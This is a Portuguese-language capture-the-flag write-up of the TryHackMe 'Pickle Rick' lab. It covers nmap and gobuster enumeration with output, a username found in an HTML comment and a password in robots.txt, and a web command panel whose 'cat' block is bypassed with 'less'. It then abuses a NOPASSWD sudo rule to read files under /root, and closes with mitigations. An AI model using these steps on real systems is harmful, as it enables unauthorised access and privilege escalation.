## Introdução

### Primeiras impressões:

A sala [Pickle Rick](https://tryhackme.com/room/picklerick) não é tão difícil e tem uma aparência amigável para os iniciantes. Ela testa seus conhecimentos básicos de reconhecimento de portas, exploração de vulnerabilidades e também linhas de comandos básicos de Linux. A máquina oferece esse teste em forma de desafio no qual você precisa achar os três ingredientes para a poção do Rick que virou um picles e quer voltar a sua forma de humano.

### Passo a Passo:

Ao iniciar a máquina você recebe o IP Alvo e a partir daí você quem analisa as vulnerabilidades e, sem contexto do que fazer.

#### Enumerando portas:
Utilizando o comando bem conhecido `nmap 10.67.168.103 -A` (A flag `-A` indica modo agressivo e é muito barulhento quanto aos testes) conseguimos identificar que o web-server possui portas 80 e 22 abertas (http e ssh). Exploraremos a porta 80.

Ao pôr o host no navegador nos deparamos com o site `Rick is sup4r cool`, aparentemente o site não mostra nada de interessante além do que já havia comentado.

#### Source-code:
Entrando no source-code da página:

```html
<!DOCTYPE html>
<html lang="en">
<head>
  <title>Rick is sup4r cool</title>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <link rel="stylesheet" href="assets/bootstrap.min.css">
  <script src="assets/jquery.min.js"></script>
  <script src="assets/bootstrap.min.js"></script>
  <style>
  .jumbotron {
    background-image: url("assets/rickandmorty.jpeg");
    background-size: cover;
    height: 340px;
  }
  </style>
</head>
<body>

  <div class="container">
    <div class="jumbotron"></div>
    <h1>Help Morty!</h1></br>
    <p>Listen Morty... I need your help, I've turned myself into a pickle again and this time I can't change back!</p></br>
    <p>I need you to <b>*BURRRP*</b>....Morty, logon to my computer and find the last three secret ingredients to finish my pickle-reverse potion. The only problem is,
    I have no idea what the <b>*BURRRRRRRRP*</b>, password was! Help Morty, Help!</p></br>
  </div>

  <!--

    Note to self, remember username!

    Username: ********

  -->

</body>
</html>

```

#### Acessando a página de login:

Achamos o Username! Mas por enquanto vamos guardar, uma vez que não sabemos se o nome é do servidor ssh ou de algum outro diretório do host. Seguindo a analogia, executei o comando do gobuster para achar os diretórios mais comuns, que também é um velho conhecido de outras write-ups:

```bash
gobuster dir -u 10.67.168.103 -w /usr/share/wordlists/dirb/common.txt -x php, html, txt
```

- A flag `-x` indica que queremos testar combinações com .php, .html ou .txt ao final dos diretórios.

=> Resultado:
```
===============================================================
[+] Url:                     http://10.67.168.103
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              ,php
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.hta                 (Status: 403) [Size: 278]
.hta.php             (Status: 403) [Size: 278]
.hta.                (Status: 403) [Size: 278]
.htaccess.php        (Status: 403) [Size: 278]
.htaccess            (Status: 403) [Size: 278]
.htaccess.           (Status: 403) [Size: 278]
.htpasswd            (Status: 403) [Size: 278]
.htpasswd.php        (Status: 403) [Size: 278]
.htpasswd.           (Status: 403) [Size: 278]
assets               (Status: 301) [Size: 315] [--> http://10.67.168.103/assets/]
denied.php           (Status: 302) [Size: 0] [--> /login.php]
index.html           (Status: 200) [Size: 1062]
login.php            (Status: 200) [Size: 882]
portal.php           (Status: 302) [Size: 0] [--> /login.php]
robots.txt           (Status: 200) [Size: 17]
server-status        (Status: 403) [Size: 278]
Progress: 13839 / 13839 (100.00%)
===============================================================
Finished
===============================================================
```
Bingo! Achamos os diretórios /login.php e /robots.txt, agora sabemos que o site possui uma página de login e pode ter algo escondido dentro de robots.txt.

Acessando /robots.txt temos uma possível senha. Vamos testá-la na página de login.

#### Na página de login:

A página /portal.php que somos direcionada após acertarmos o usuário e a senha é um painel de comandos que está localizado no www.data do server. Agora basta acharmos os igredientes localizado no próprio servidor. 

#### Primeiro ingrediente:

Rodando `ls` no painel, vemos alguns arquivos, entre eles o do primeiro ingrediente e um `clue.txt`. Como o `cat` está bloqueado, usamos o `less`:

```bash
less Sup3rS3cretPickl3Ingred.txt
```

Primeiro ingrediente encontrado! Agora vamos ver o que o `clue.txt` diz:

```bash
less clue.txt
```

A dica manda procurar em outras pastas do sistema, então vamos explorar além do diretório atual.

#### Segundo ingrediente:

Listando o `/home`, vemos que existem usuários no sistema:

```bash
ls -la /home
```

Entrando na pasta do usuário `rick`:

```bash
ls -la /home/rick
```

Lá está o arquivo `second ingredients`. Como o nome tem espaço, precisamos usar aspas:

```bash
less "/home/rick/second ingredients"
```

Segundo ingrediente encontrado!

#### Terceiro ingrediente:

O último ingrediente costuma ficar em um lugar que só o root acessa. Vamos verificar se o nosso usuário (`www-data`) tem permissão de usar `sudo`:

```bash
sudo -l
```

O resultado mostra que podemos executar qualquer comando como root sem senha (`NOPASSWD: ALL`). Isso é uma má configuração grave: um usuário de serviço web nunca deveria ter esse privilégio.

Com isso, listamos a pasta `/root`:

```bash
sudo ls -la /root
```

E lemos o arquivo do terceiro ingrediente:

```bash
sudo less /root/3rd.txt
```

Terceiro ingrediente encontrado!

## Conclusão

A máquina mostra como pequenas falhas se encadeiam: um comentário esquecido no HTML (usuário), um `robots.txt` com informação sensível (senha), um painel de comandos sem restrição real (só o `cat` bloqueado) e um `sudo` liberado para o `www-data`. Mitigações: não deixar credenciais em comentários ou `robots.txt`, usar lista de bloqueio de comandos com cuidado (é fácil de contornar), e aplicar o princípio do menor privilégio no `sudoers`.
